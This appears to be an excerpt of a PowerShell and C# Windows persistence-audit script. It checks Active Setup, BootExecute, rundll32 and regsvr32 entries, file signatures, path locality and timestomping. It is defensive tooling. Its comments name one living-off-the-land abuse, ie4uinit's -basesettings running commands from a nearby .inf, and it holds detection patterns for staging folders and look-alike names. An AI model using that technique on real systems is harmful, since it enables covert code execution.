    static int[] Kids(byte[] b, int start, int end) {
        System.Collections.Generic.List<int> k = new System.Collections.Generic.List<int>();
        int p = start, tg, s, e;
        while (p < end) { if (!Node(b, p, end, out tg, out s, out e)) return null; k.Add(p); p = e; }
        return k.ToArray();
    }
    // The signature value of the first SignerInfo of a CMS SignedData
    // ContentInfo (what an RFC 3161 timestamp's imprint covers); null when
    // the structure is not that.
    public static byte[] SignerSignature(byte[] der) {
        int tg, s, e, tg2, s2, e2;
        if (!Node(der, 0, der.Length, out tg, out s, out e) || tg != 0x30) return null;
        int[] ci = Kids(der, s, e); if (ci == null || ci.Length < 2) return null;
        if (!Node(der, ci[1], e, out tg, out s2, out e2) || tg != 0xA0) return null;
        if (!Node(der, s2, e2, out tg, out s, out e) || tg != 0x30) return null;
        int[] sd = Kids(der, s, e); if (sd == null) return null;
        int sis = -1;
        foreach (int k in sd) { if (Node(der, k, e, out tg2, out s2, out e2) && tg2 == 0x31) sis = k; }
        if (sis < 0) return null;
        Node(der, sis, e, out tg, out s, out e);
        int[] infos = Kids(der, s, e); if (infos == null || infos.Length < 1) return null;
        if (!Node(der, infos[0], e, out tg, out s, out e) || tg != 0x30) return null;
        int[] si = Kids(der, s, e); if (si == null) return null;
        foreach (int k in si) {
            if (Node(der, k, e, out tg2, out s2, out e2) && tg2 == 0x04) { byte[] r = new byte[e2 - s2]; Array.Copy(der, s2, r, 0, r.Length); return r; }
        }
        return null;
    }
    static string Oid(byte[] b, int s, int e) {
        if (e <= s) return "";
        System.Text.StringBuilder t = new System.Text.StringBuilder();
        int first = b[s]; t.Append(first / 40); t.Append('.'); t.Append(first % 40);
        long v = 0;
        for (int i = s + 1; i < e; i++) { v = (v << 7) | (uint)(b[i] & 0x7f); if ((b[i] & 0x80) == 0) { t.Append('.'); t.Append(v); v = 0; } }
        return t.ToString();
    }
    // An RFC 3161 TSTInfo: the imprint's hash algorithm and value, and the
    // time as a FILETIME (UTC). False when it is not that.
    public static bool TstInfo(byte[] der, out string hashOid, out byte[] hashed, out long genTime) {
        hashOid = ""; hashed = null; genTime = 0;
        int tg, s, e, tg2, s2, e2;
        if (der == null || !Node(der, 0, der.Length, out tg, out s, out e) || tg != 0x30) return false;
        int seqEnd = e;
        int[] k = Kids(der, s, e); if (k == null || k.Length < 5) return false;
        if (!Node(der, k[2], e, out tg, out s2, out e2) || tg != 0x30) return false;
        int[] mi = Kids(der, s2, e2); if (mi == null || mi.Length < 2) return false;
        int ts, te;
        if (!Node(der, mi[0], e2, out tg, out ts, out te) || tg != 0x30) return false;
        if (!Node(der, ts, te, out tg2, out s, out e) || tg2 != 0x06) return false;
        hashOid = Oid(der, s, e);
        if (!Node(der, mi[1], e2, out tg, out s, out e) || tg != 0x04) return false;
        hashed = new byte[e - s]; Array.Copy(der, s, hashed, 0, hashed.Length);
        if (!Node(der, k[4], seqEnd, out tg, out s, out e) || tg != 0x18) return false;
        string gt = System.Text.Encoding.ASCII.GetString(der, s, e - s);
        if (gt.Length < 15 || gt[gt.Length - 1] != 'Z') return false;
        DateTime d;
        if (!DateTime.TryParseExact(gt.Substring(0, 14), "yyyyMMddHHmmss", System.Globalization.CultureInfo.InvariantCulture, System.Globalization.DateTimeStyles.AdjustToUniversal | System.Globalization.DateTimeStyles.AssumeUniversal, out d)) return false;
        genTime = d.ToFileTimeUtc();
        return true;
    }
}
"@
# THE LINES WINDOWS, EDGE AND CHROME ARE KNOWN TO KEEP HERE. [OK] means one
# of these and nothing else. A known program must be written with its full
# path, sit at its own location, be signed by its maker and carry the name it
# was built with (its version resource); its arguments must all be in its
# list below (lower case; compared after folding A-Z). Any other validly
# signed line is [INFO]: listed, not cleared. MEASURED on the CI runner
# (Windows Server, 2026-11-28) unless marked recalled; a recalled line that
# is wrong then reads [INFO] or WARNING, never [OK] for something else.
function Get-KnownArgs {
    param([string]$Leaf)
    # -userconfig measured; -cleariconcache recalled (Windows 10 and 11).
    # Not here on purpose: -basesettings, which reads an .inf beside the
    # program and runs what it lists (a known way to abuse a copy of it).
    if (Test-Same $Leaf 'ie4uinit.exe') { return @('-userconfig', '-cleariconcache') }
    if (Test-Same $Leaf 'unregmp2.exe') { return @('/firstlogon', '/showwmp') }
    # Edge's Installer\setup.exe and Chrome's chrmstp.exe: all measured.
    if (Test-Same $Leaf 'setup.exe') { return @('--configure-user-settings', '--verbose-logging', '--system-level', '--msedge') }
    if (Test-Same $Leaf 'chrmstp.exe') { return @('--configure-user-settings', '--verbose-logging', '--system-level') }
    # Recalled.
    if (Test-Same $Leaf 'winmail.exe') { return @('ocinstalluserconfigoe') }
    return @()
}
# rundll32: "<dll leaf, lower case>|<entry point, exact>|<text after it,
# exact>", the DLL being Microsoft's own file of that name in System32 or
# SysWOW64. An entry point's name is matched by the loader letter for letter,
# so it is compared that way. The last line is RECALLED ("Browser
# Customizations", {60B49E34-C7CC-11D0-8953-00A0C90347FF}, Windows 7 to 10)
# and is the only one allowed text after its entry point.
$script:KnownDllCalls = @('iesetup.dll|IEHardenAdmin|', 'iesetup.dll|IEHardenUser|', 'mscories.dll|Install|', 'iedkcs32.dll|BrandIEActiveSetup|SIGNUP')
# regsvr32: "<dll leaf>|<switches, lower case, sorted by character code>".
# Both RECALLED (older Windows; today's keep '/UserInstall' and 'U' alone,
# which is measured).
$script:KnownRegsvr = @('themeui.dll|/i:/userinstall /n /s', 'shell32.dll|/i:u /n /s')
# Session Manager values that hold programs it runs. BootExecute and
# SetupExecute are Microsoft's documented pair; the others are read by the
# same code (Sysinternals Autoruns lists Execute and S0InitialCommand under
# "Boot Execute") and are empty or absent on a normal machine.
$script:BootValues = @('BootExecute', 'BootExecuteNoPnpSync', 'SetupExecute', 'SetupExecuteNoPnpSync', 'PlatformExecute', 'Execute', 'S0InitialCommand')
# Get-CreateProcessTries (pinned copy) stops after this many tries.
$script:MaxTries = 24
# Budgets. The longest measured StubPath is under 200 characters; one of
# 31,000 made the second version probe the disk 8,003 times, and 800
# characters of %PATH% repeated expand to hundreds of thousands. CreateProcess
# itself refuses a module path of MAX_PATH (260) or more.
$script:MaxStubLength = 2000
$script:MaxBootEntryLength = 512
$script:MaxBootEntries = 64
$script:MaxArgTokens = 48
$script:MaxEntries = 512
$script:MaxPath = 259
# Arguments this check can account for without knowing the program: a plain
# switch, a switch with a plain value, a plain word. (\z, not $: a token must
# END there, not end before a line break.)
$script:RxSwitch = '^(?:-{1,2}|/)[A-Za-z][A-Za-z0-9_-]*(?:[:=]/?[A-Za-z0-9_]+)?\z'
$script:RxPlainSwitch = '^(?:-{1,2}|/)[A-Za-z][A-Za-z0-9_-]*\z'
$script:RxWord = '^[A-Za-z][A-Za-z0-9_]*\z'
$script:RxGuid = '^\{[0-9A-Fa-f]{8}(?:-[0-9A-Fa-f]{4}){3}-[0-9A-Fa-f]{12}\}\z'
$script:RxSwitchGuid = '^/[A-Za-z]{1,8}\{[0-9A-Fa-f]{8}(?:-[0-9A-Fa-f]{4}){3}-[0-9A-Fa-f]{12}\}\z'
# msiexec's own switch forms (Microsoft, "Msiexec command-line options"):
# /i /x /fou /qn /qb! /qb-! /qn+ /passive /norestart /l*v ...
$script:RxMsiSwitch = '^[-/][A-Za-z][A-Za-z*!+-]{0,14}\z'
$script:RxMsiLog = '^[-/](?:l[a-z*!+]*|log)\z'
$script:RxExport = '^[A-Za-z_@?$][A-Za-z0-9_@?$]*\z'
# True only in a 32-bit PowerShell on a 64-bit Windows (set by the live
# section): there %ProgramFiles% names the x86 folder.
$script:wow64 = $false

# Pinned shared copies (tools/lint_shared_copies.ps1): byte-identical to
# the other tools' copies.
# Live. Four states, never two: nokey|unreadable|absent|present.
function Read-RegValueState {
    param([string]$KeyPath, [string]$Name)
    $k = $null
    try { $k = Get-Item -LiteralPath $KeyPath -ErrorAction Stop }
    catch {
        if ($_.Exception -is [System.Management.Automation.ItemNotFoundException]) { return @{ State = 'nokey'; Value = $null; Kind = ''; Error = '' } }
        return @{ State = 'unreadable'; Value = $null; Kind = ''; Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message) }
    }
    try {
        if (@($k.GetValueNames()) -notcontains $Name) { return @{ State = 'absent'; Value = $null; Kind = ''; Error = '' } }
        return @{ State = 'present'; Value = $k.GetValue($Name, $null); Kind = [string]$k.GetValueKind($Name); Error = '' }
    } catch { return @{ State = 'unreadable'; Value = $null; Kind = ''; Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message) } }
}

# Registry key last-write time, via RegQueryInfoKey (the provider does not
# expose it); every failure degrades to $null.
function Get-RegKeyLastWrite {
    param([string]$KeyPath)
    if (-not $KeyPath) { return $null }
    try {
        if (-not ([System.Management.Automation.PSTypeName]'DozeSec.RegTime').Type) {
            Add-Type -ErrorAction Stop -Namespace DozeSec -Name RegTime -MemberDefinition @'
[DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
public static extern int RegQueryInfoKey(IntPtr hKey, System.Text.StringBuilder lpClass,
    IntPtr lpcchClass, IntPtr lpReserved, IntPtr lpcSubKeys, IntPtr lpcbMaxSubKeyLen,
    IntPtr lpcbMaxClassLen, IntPtr lpcValues, IntPtr lpcbMaxValueNameLen,
    IntPtr lpcbMaxValueLen, IntPtr lpcbSecurityDescriptor, out long lpftLastWriteTime);
'@
        }
    } catch { return $null }
    $key = $null
    try {
        # Accept both provider paths (HKLM:\...) and PSPath forms.
        $p = $KeyPath -replace '^Microsoft\.PowerShell\.Core\\Registry::', ''
        $p = $p -replace '^HKEY_LOCAL_MACHINE\\', 'HKLM:\' -replace '^HKEY_CURRENT_USER\\', 'HKCU:\'
        $key = Get-Item -LiteralPath $p -EA Stop
        $ft = [long]0
        $rc = [DozeSec.RegTime]::RegQueryInfoKey($key.Handle.DangerousGetHandle(),
            $null, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero,
            [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero,
            [IntPtr]::Zero, [ref]$ft)
        if ($rc -ne 0 -or $ft -le 0) { return $null }
        return [datetime]::FromFileTime($ft)
    } catch { return $null }
}

# Where a path from data points: 'local' (a plain drive-letter path on a
# drive that is on this PC -- the only kind that may be opened), 'remote'
# (a network or device path -- anything that begins \\ and is not a plain
# \\?\C:\ form -- or a drive letter Windows reports as a network drive),
# 'absent' (a drive letter that is not there for THIS token -- a USB stick
# gone, or a user's mapped drive an elevated audit does not see: nothing
# can be opened), or 'odd' (relative, a stream, a wildcard,
# a drive of unknown type). The path came from data
# somebody else can write (a registry value, a task, a process's own report
# of itself, an event). Opening \\host\share\x -- or a path on a mapped
# drive -- makes this audit connect to that computer and offer it the
# signed-in account's credentials, from an elevated process, and breaks
# -readonly's "no network connections". The drive's type is read from the
# table Windows keeps of its drives: no file is opened and nothing is sent.
# Not closed: a link on a local drive that leads to a server. A self-test
# names the drive type in $script:DriveKindProbe (letter -> type word);
# live, Windows is asked.
function Get-PathLocality {
    param([string]$Path)
    $p = [string]$Path
    if ($p -cmatch '\A\\\\\?\\[A-Za-z]:\\') {
        if ($p.Contains('/') -or $p -cmatch '\\\.\.(\\|\z)') { return 'odd' }
        $p = $p.Substring(4)
    }
    $p = $p.Replace('/', '\')
    if ($p -cmatch '\A\\\\' -or $p -cmatch '\A\\\?\?\\UNC\\') { return 'remote' }
    if ($p.Length -lt 3 -or $p.Length -gt 32000) { return 'odd' }
    if ($p -cnotmatch '\A[A-Za-z]:\\') { return 'odd' }
    if ($p.Substring(2) -cmatch '[*?"<>|:\x00-\x1F]') { return 'odd' }
    $k = ''
    try {
        if ($script:DriveKindProbe) { $k = [string](& $script:DriveKindProbe $p.Substring(0, 1)) }
        else { $k = [string]([IO.DriveInfo]$p.Substring(0, 1)).DriveType }
    } catch { $k = '' }
    if ($k -ceq 'Fixed' -or $k -ceq 'Removable' -or $k -ceq 'Ram' -or $k -ceq 'CDRom') { return 'local' }
    if ($k -ceq 'Network') { return 'remote' }
    if ($k -ceq 'NoRootDirectory') { return 'absent' }
    return 'odd'
}

# May this path be opened? Only a 'local' one (Get-PathLocality). A caller
# that opens a \\?\C:\... form opens the same file, on the same drive
# (written with backslashes and no .. in it, which Windows takes as a
# literal name; \\.\C:\ and //?/C:/ are not accepted, because there a ..
# is resolved and can lead off the drive).
function Test-LocalFilePath {
    param([string]$Path)
    return ((Get-PathLocality $Path) -ceq 'local')
}

# WHEN did this appear? Registry times are per KEY; file times can be forged.
function Get-WhenLine {
    param([string]$KeyPath = '', [string]$FilePath = '')
    $parts = @()
    if ($KeyPath) {
        $lw = Get-RegKeyLastWrite $KeyPath
        if ($null -ne $lw) { $parts += ("registry key last modified {0}" -f $lw.ToString('yyyy-MM-dd HH:mm:ss')) }
    }
    # A file's times are read only from a local drive (Test-LocalFilePath).
    if ($FilePath -and (Test-LocalFilePath $FilePath)) {
        try {
            $f = Get-Item -LiteralPath $FilePath -EA Stop
            $parts += ("file written {0}" -f $f.LastWriteTime.ToString('yyyy-MM-dd HH:mm:ss'))
            # Creation AFTER last-write is the classic timestomp tell, so show
            # creation whenever the two disagree in either direction.
            if ($f.CreationTime -and $f.CreationTime -ne $f.LastWriteTime) {
                $parts += ("created {0}" -f $f.CreationTime.ToString('yyyy-MM-dd HH:mm:ss'))
            }
        } catch {}
    }
    if ($parts.Count -eq 0) { return $null }
    return ("  when: {0}" -f ($parts -join '  |  '))
}

$script:whenCaveatShown = $false
function Write-WhenCaveat {
    if ($script:whenCaveatShown) { return }
    $script:whenCaveatShown = $true
    '  note: registry times are per KEY (any value change updates them) and file times can be forged (timestomping, T1070.006) -- treat them as leads, not proof.'
}

# PURE, and a pinned shared copy (unquoted_service_check.ps1 holds the other).
# The tries CreateProcess makes for an UNQUOTED command line, in order
# (Microsoft, CreateProcessW with no module name): one per prefix that ends
# at a space or a tab, taken as-is when its last path component has a dot,
# with .exe appended when it has none. Only a space and a tab separate: a
# no-break space is part of a name. Every comparison is by character code.
# Returns @( @{ Try; ArgLike } ).
function Get-CreateProcessTries {
    param([string]$CommandLine)
    $out = New-Object System.Collections.ArrayList
    $s = ([string]$CommandLine).TrimEnd(' ', "`t")
    if ($s.Length -eq 0 -or $s[0] -ceq [char]34) { return @() }
    $ends = New-Object System.Collections.ArrayList
    for ($i = 1; $i -lt $s.Length; $i++) {
        if (($s[$i] -ceq [char]32 -or $s[$i] -ceq [char]9) -and $s[$i - 1] -cne [char]32 -and $s[$i - 1] -cne [char]9) { [void]$ends.Add($i) }
    }
    [void]$ends.Add($s.Length)
    foreach ($e in $ends) {
        if ($out.Count -ge $script:MaxTries) { break }
        $pre = $s.Substring(0, $e)
        if ($pre[$pre.Length - 1] -ceq [char]92) { continue }
        $last = $pre.Substring($pre.LastIndexOf([char]92) + 1)
        $tok = @($pre -csplit '[ \t]+')[-1]
        $try = $(if ($last.Contains('.')) { $pre } else { $pre + '.exe' })
        [void]$out.Add(@{ Try = $try; ArgLike = ($tok -cmatch '^[-/]') })
    }
    return @($out.ToArray())
}

# PURE. Windows path arithmetic as strings: Join-Path asks the provider for
# the drive (it fails for a drive this machine lacks, and on Linux for every
# drive), and IO.Path splits on '/' only on Linux, so the self-test would not
# mean what it means on Windows.
function Join-WinPath { param([string]$A, [string]$B) return ($A.TrimEnd('\') + '\' + $B.TrimStart('\')) }
function Get-WinLeaf { param([string]$P) return ([string]$P).Substring((Get-LastIndexOf ([string]$P) '\') + 1) }

# PURE. Text from the registry or the disk, made safe to print: one line, and
# every character outside plain ASCII shown by its number. A key name holding
# a line break could otherwise write a report line of its own, and a letter
# that only LOOKS like K or i (U+212A, U+0130) would pass for one -- the
# report goes through the console's code page, which draws both as the plain
# letter.
$script:ShowEval = [System.Text.RegularExpressions.MatchEvaluator]{
    param($m)
    $c = [int][char]$m.Value
    if ($c -lt 32 -or ($c -ge 127 -and $c -le 159) -or $c -eq 8232 -or $c -eq 8233) { ' ' } else { '<U+{0:X4}>' -f $c }
}
function Get-CleanText {
    param([string]$Text)
    return ([regex]::Replace([string]$Text, '[^\x20-\x7E]', $script:ShowEval)).Trim(' ')
}

# PURE. A drive-rooted path as Windows itself normalises it (Microsoft, "File
# path formats on Windows systems"): '.' and '..' are resolved, repeated and
# forward slashes are one backslash, a segment loses ONE trailing period, and
# the last segment loses every trailing period and space. So
# "C:\Users\.\Public", "C:\Users\\Public" and "C:\Windows\Tasks." are judged
# as the folders they are. A folder name keeps a trailing SPACE: Windows does.
function Get-NormalWinPath {
    param([string]$P)
    $p0 = [string]$P
    if ($p0 -cnotmatch '^[A-Za-z]:[\\/]') { return $p0 }
    $segs = @($p0.Substring(3) -csplit '[\\/]')
    $keep = New-Object System.Collections.Generic.List[string]
    for ($i = 0; $i -lt $segs.Count; $i++) {
        $seg = [string]$segs[$i]
        if ($seg.Length -eq 0 -or (Test-Same $seg '.')) { continue }
        if (Test-Same $seg '..') { if ($keep.Count) { $keep.RemoveAt($keep.Count - 1) }; continue }
        if ($seg -cnotmatch '^\.+\z') {
            if ($i -eq $segs.Count - 1) { $seg = $seg.TrimEnd('.', ' ') }
            elseif ((Test-Ends $seg '.') -and -not (Test-Ends $seg '..')) { $seg = $seg.Substring(0, $seg.Length - 1) }
        }
        if ($seg.Length -eq 0) { continue }
        $keep.Add($seg)
    }
    return ($p0.Substring(0, 2) + '\' + ($keep.ToArray() -join '\'))
}

# PURE. A file name with no folder that may be looked up on the search path:
# no separator, no drive, no stream, no wildcard, not a device.
function Test-PlainName {
    param([string]$Name)
    $n = [string]$Name
    if ($n.Length -eq 0 -or $n.Length -gt 255) { return $false }
    if ($n -cmatch '[\\/:*?"<>|\x00-\x1F]') { return $false }
    if ((Get-AsciiFold $n) -cmatch $script:DeviceNameRx) { return $false }
    return $true
}

# PURE. May this path be opened? Only a plain file path on a drive Windows
# reports as local and fixed, short enough for CreateProcess to run. Not a
# network path, not a drive that is mapped, removable or missing, not a
# device name, not a stream, not a name no file can have. (An external USB
# disk or a mounted disk image can report as fixed too.) $DriveKind: drive
# letter -> the DriveType word.
function Test-OpenablePath {
    param([string]$Path, [scriptblock]$DriveKind)
    $p = [string]$Path
    if ($p.Length -gt $script:MaxPath) { return $false }
    if ($p -cnotmatch '^[A-Za-z]:\\') { return $false }
    if ($p.Substring(2) -cmatch '[:*?"<>|\x00-\x1F]') { return $false }
    foreach ($seg in @((Get-AsciiFold $p.Substring(3)) -csplit '\\')) {
        if ($seg -cmatch $script:DeviceNameRx) { return $false }
    }
    $k = ''
    try { $k = [string](& $DriveKind $p.Substring(0, 1)) } catch { $k = '' }
    return (Test-Same $k 'Fixed')
}

# PURE. A normalised path that NO file can have, so Windows cannot run it:
# too long for CreateProcess, a character no file name holds, or a colon in
# a folder name. (A colon in the LAST name is a stream, which can exist.)
function Test-ImpossibleName {
    param([string]$Path)
    $p = [string]$Path
    if ($p.Length -gt $script:MaxPath) { return $true }
    if ($p -cnotmatch '^[A-Za-z]:\\') { return $false }
    $rest = $p.Substring(3)
    if ($rest -cmatch '[*?"<>|\x00-\x1F]') { return $true }
    $segs = @($rest -csplit '\\')
    for ($i = 0; $i -lt $segs.Count - 1; $i++) { if ($segs[$i].Contains(':')) { return $true } }
    return $false
}

function Get-MaxSev {
    param([string]$A, [string]$B)
    if ($A -eq 'CRITICAL' -or $B -eq 'CRITICAL') { return 'CRITICAL' }
    if ($A -eq 'WARNING'  -or $B -eq 'WARNING')  { return 'WARNING' }
    return 'OK'
}

# The marker IS the route to the findings ledger. True when it was written
# (or there was nothing to write); the caller withholds its done marker when
# one could not be, so the bats raise "produced no verdict".
function Write-Marker {
    param([string]$Name, [string]$Sev)
    if ($Sev -eq 'OK') { return $true }
    # A severity word, 'done', or a count (the deferral marker): nothing else
    # is written where the bats will read it.
    # (Self-contained: tests\marker_selftest.ps1 lifts this function out alone.)
    $w = [string]$Sev
    if (-not ($w -ceq 'WARNING' -or $w -ceq 'CRITICAL' -or $w -ceq 'done' -or $w -cmatch '^[0-9]{1,4}\z')) { return $false }
    try {
        if (-not (Test-Path -LiteralPath $MarkerDir)) { New-Item -ItemType Directory -Path $MarkerDir -Force -ErrorAction Stop | Out-Null }
        Set-Content -LiteralPath (Join-Path $MarkerDir ("dz_{0}.txt" -f $Name)) -Value $Sev -Encoding ASCII -ErrorAction Stop
        return $true
    } catch { return $false }
}

function Get-OneLine {
    param([string]$Text)
    return (([string]$Text) -creplace '\s+', ' ').Trim(' ')
}

# The one door to the disk for a path that came from the registry. $Probe: a
# path -> @{ State = signed|unsigned|unverified|absent|unread|dir|reparse; CN;
# Status; Why; RealPath; OriginalName; Pe; Link }. It is called ONLY for a
# path Test-OpenablePath allows; anything else comes back 'notlocal' without
# being touched. 'reparse' is the probe saying the path runs through a link
# or a placeholder, which it did not follow. A probe that throws, or answers
# with nothing, is 'unread' -- never 'absent'. RealPath is the path as the
# disk spells it when the probe could tell, else the normalised path as given.
function Get-FileFacts {
    param([string]$Path, [scriptblock]$Probe, [scriptblock]$DriveKind)
    $p = Get-NormalWinPath $Path
    if (-not (Test-OpenablePath $p $DriveKind)) { return @{ State = 'notlocal'; RealPath = $p } }
    $f = $null
    try { $f = & $Probe $p } catch { $f = @{ State = 'unread'; Why = (Get-OneLine $_.Exception.Message) } }
    $g = @{ State = 'unread'; Why = 'the file probe gave no answer'; RealPath = $p }
    if ($f -is [hashtable]) { foreach ($k in @($f.Keys)) { $g[$k] = $f[$k] } }
    if (-not $g.RealPath) { $g.RealPath = $p }
    $g.RealPath = Get-NormalWinPath ([string]$g.RealPath)
    return $g
}

# Is a file there, by a probe's answer? (Anything but "not there": a file
# that could not be read is there.)
function Test-Present {
    param($Facts)
    $s = [string]$Facts.State
    return (-not ($s -eq 'absent' -or $s -eq 'dir' -or $s -eq 'notlocal' -or $s -eq 'reparse'))
}

# The one way a name without a folder is looked up. $Which: a plain file
# name -> its full path on this account's search path, or ''. Never called
# for a name that holds a drive, a separator, a stream or a device name.
function Find-OnSearchPath {
    param([string]$Name, [scriptblock]$Which)
    if (-not (Test-PlainName $Name)) { return '' }
    $w = ''
    try { $w = [string](& $Which $Name) } catch { $w = '' }
    return $w
}

# PURE. The decisions of a walk down a path, before anything on it is opened
# -- kept apart from the disk so they can be tested: top down, every folder
# and the file itself.
#   - A link or a placeholder is never followed: a link on this drive can
#     lead to a network path. ('reparse')
#   - Only "not found" ends the walk as absent. A folder whose attributes
#     could not be read is 'unread', and nothing below it is touched.
#   - A folder name that ends in a space or a period is looked for, exactly,
#     in the list of names of the folder that holds it -- and only AFTER that
#     folder has itself been walked. Windows keeps such a name (Microsoft,
#     "File path formats on Windows systems") while .NET may trim it and
#     open another path, so nothing below it is opened.
# $Attr: path -> @{ Ok; Value (attributes) } | @{ Missing = $true } | @{ Why; Denied }
# $Tag:  path -> the reparse tag, or $null when it could not be read
# $List: folder -> @{ Ok; Names } | @{ Missing = $true } | @{ Why; Denied }
# Returns @{ State = go | absent | unread | reparse; Why; Denied (unread:
# the answer was "access denied", which a standard-user token can explain);
# Link; Have (the part of the path that was found on disk, '' when none);
# Leaf (go only: present | missing) }.
function Get-PathWalk {
    param([string]$Path, [scriptblock]$Attr, [scriptblock]$Tag, [scriptblock]$List)
    $segs = @(([string]$Path).Substring(3) -csplit '\\')
    $acc = ([string]$Path).Substring(0, 2)
    $have = ''
    for ($i = 0; $i -lt $segs.Count; $i++) {
        $seg = [string]$segs[$i]
        if ($i -lt $segs.Count - 1 -and ((Test-Ends $seg ' ') -or (Test-Ends $seg '.'))) {
            $l = & $List ($acc + '\')
            if (-not ($l -is [hashtable])) { return @{ State = 'unread'; Why = 'the folder could not be listed'; Have = $have } }
            if ($l.Missing) { return @{ State = 'absent'; Have = $have } }
            if (-not $l.Ok) { return @{ State = 'unread'; Why = [string]$l.Why; Denied = [bool]$l.Denied; Have = $have } }
            $base = $seg.TrimEnd('.', ' ')
            foreach ($n in @($l.Names)) {
                # A name ending in a space is kept as it is; one ending in
                # periods may be read either way, so any name that begins
                # like it counts.
                if ((Test-SameName ([string]$n) $seg) -or ((Test-Ends $seg '.') -and (Test-StartsName ([string]$n) $base))) {
                    return @{ State = 'unread'; Why = 'it lies under a folder whose name ends in a space or a period, which this audit does not open'; Have = $have }
                }
            }
            return @{ State = 'absent'; Have = $have }
        }
        $acc = $acc + '\' + $seg
        $a = & $Attr $acc
        if (-not ($a -is [hashtable])) { return @{ State = 'unread'; Why = 'its attributes could not be read'; Have = $have } }
        if ($a.Missing) {
            # A folder on the way that is not there: the path is not there.
            # The file itself is left to the caller, who asks its folder.
            if ($i -lt $segs.Count - 1) { return @{ State = 'absent'; Have = $have } }
            return @{ State = 'go'; Have = $have; Leaf = 'missing' }
        }
        if (-not $a.Ok) { return @{ State = 'unread'; Why = [string]$a.Why; Denied = [bool]$a.Denied; Have = $have } }
        $v = [int]$a.Value
        if (($v -band 0x400) -ne 0) {
            # 0x80000017 (WOF) is a file Windows itself keeps compressed: not
            # a link, not a placeholder. Any other tag, or none readable, is.
            $t = & $Tag $acc
            if ($null -eq $t -or [uint32]$t -ne [uint32]2147483671) { return @{ State = 'reparse'; Link = $acc; Have = $have } }
        }
        # A file where a folder is needed: nothing can lie below it.
        if ($i -lt $segs.Count - 1 -and ($v -band 0x10) -eq 0) { return @{ State = 'absent'; Have = $have } }
        $have = $acc
    }
    return @{ State = 'go'; Have = $have; Leaf = 'present' }
}

# PURE, by name: the ACL is not read. Directly in System32 or SysWOW64?
function Test-InSystemDir {
    param([string]$P, [string]$SystemRoot)
    $q = Get-AsciiFold ([string]$P)
    $root = (Get-AsciiFold $SystemRoot).TrimEnd('\')
    foreach ($d in @('\system32\', '\syswow64\')) {
        $pre = $root + $d
        if ((Test-Starts $q $pre) -and $q.Length -gt $pre.Length -and -not $q.Substring($pre.Length).Contains('\')) { return $true }
    }
    return $false
}

# PURE, by name. A place only an administrator can put a file on a default
# install: the Windows folder (less the folders users can write), Program
# Files on the system drive, and the root of the system drive. The folder's
# permissions are NOT read.
function Test-AdminOnlyPath {
    param([string]$P, [string]$SystemRoot)
    $q = Get-AsciiFold (Get-NormalWinPath ([string]$P))
    $root = (Get-AsciiFold $SystemRoot).TrimEnd('\')
    if (Test-Starts $q ($root + '\')) {
        # Every name Windows keeps under its own folder is plain ASCII. A
        # letter outside it could be one the disk reads as an ASCII letter
        # (which letters it folds is not measured here), and "Trac<dotless
        # i>ng" would then be the user-writable Tracing folder under a
        # spelling the list below does not hold: not judged by name.
        if ($q -cmatch '[^\x20-\x7E]') { return $false }
        return (($q + '\') -cnotmatch $script:UserWritableWindowsRx)
    }
    $drive = $root.Substring(0, 2)
    foreach ($pf in @('\program files\', '\program files (x86)\')) {
        if ((Test-Starts $q ($drive + $pf)) -and $q.Length -gt ($drive + $pf).Length) { return $true }
    }
    # A file directly in the root of the system drive.
    return ((Test-Starts $q ($drive + '\')) -and $q.Length -gt 3 -and -not $q.Substring(3).Contains('\'))
}

# PURE. A staging folder anywhere in the text, as Windows would read the
# paths in it. The text is normalised as a whole first -- forward slashes,
# doubled separators, '.', 'x\..' and a trailing period on a folder name --
# so "\Users\.\Public\x", "/Users/Public/x" and "..\..\Users\Public\x" are
# found with or without a drive letter, and "...\Temp\..\x.exe" (which is
# NOT in Temp) is not. The pattern is a literal folder name, so normalising
# can only uncover a spelling that was hiding one. $Skip: text to leave out
# (a log file msiexec is told to write).
function Test-StagingText {
    param([string]$Text, [string]$Skip = '')
    $t = Get-AsciiFold ([string]$Text)
    if ($Skip) { $t = $t.Replace((Get-AsciiFold $Skip), ' ') }
    $t = $t.Replace('/', '\')
    for ($i = 0; $i -lt 32; $i++) {
        $u = $t -creplace '\\(?:\.?\\)+', '\'
        $u = $u -creplace '([^\\. \t"])\.(?=\\)', '$1'
        $u = $u -creplace '\\[^\\ \t":]+\\\.\.(?=\\|\z|[ \t"])', ''
        if (Test-Same $u $t) { break }
        $t = $u
    }
    if ($t -cmatch $script:StagingRx) { return $true }
    # The staging folder itself as the last thing named: "C:\Users\Public"
    # in quotes, or at the end of the line.
    return ($t -cmatch '\\(?:temp|downloads|users\\public)(?:"|\z)')
}

# PURE. The first word of a command line: a quoted path, or up to the space.
function Get-FirstToken {
    param([string]$Line)
    $l = ([string]$Line).Trim(' ', "`t")
    if ($l.Length -gt 0 -and $l[0] -ceq [char]34) { $e = Get-IndexOf $l '"' 1; if ($e -gt 1) { return $l.Substring(1, $e - 1) } }
    return @($l -csplit '[ \t]+')[0]
}

# PURE. Is the signer Microsoft itself? The whole name, not its beginning.
function Test-MicrosoftSigner {
    param([string]$CN)
    return (Test-InList ([string]$CN) $script:MicrosoftSigners)
}

# PURE. The name a file was built with (its version resource), lower case,
# without the ".mui" Windows adds when the resource lives in a language file
# (MEASURED on the runner: System32\rundll32.exe reads 'RUNDLL32.EXE.MUI',
# the SysWOW64 one 'RUNDLL32.EXE').
function Get-BuiltName {
    param($Facts)
    $o = Get-AsciiFold (([string]$Facts.OriginalName).Trim(' '))
    if (Test-Ends $o '.mui') { $o = $o.Substring(0, $o.Length - 4) }
    return $o
}

# PURE. The line that explains "<U+....>", added once when a report holds
# one. (The report goes through the console's code page, which would draw a
# look-alike letter as the plain one, so such a character is shown by its
# number.)
function Get-CodePointNote {
    param([string[]]$Lines)
    foreach ($l in @($Lines)) {
        if (([string]$l) -cmatch '<U\+[0-9A-F]{4}>') {
            return "[INFO] A <U+....> in a line above is ONE character outside plain ASCII that is in the entry itself, shown by its number. Windows' own folders and programs have none in their names, so in such a name it is a reason to look twice: a name can be made to look like another this way. In another vendor's folder it is usually a letter of your language."
        }
    }
    return ''
}

# PURE. Is this BootExecute entry Windows' own disk check? autochk with only
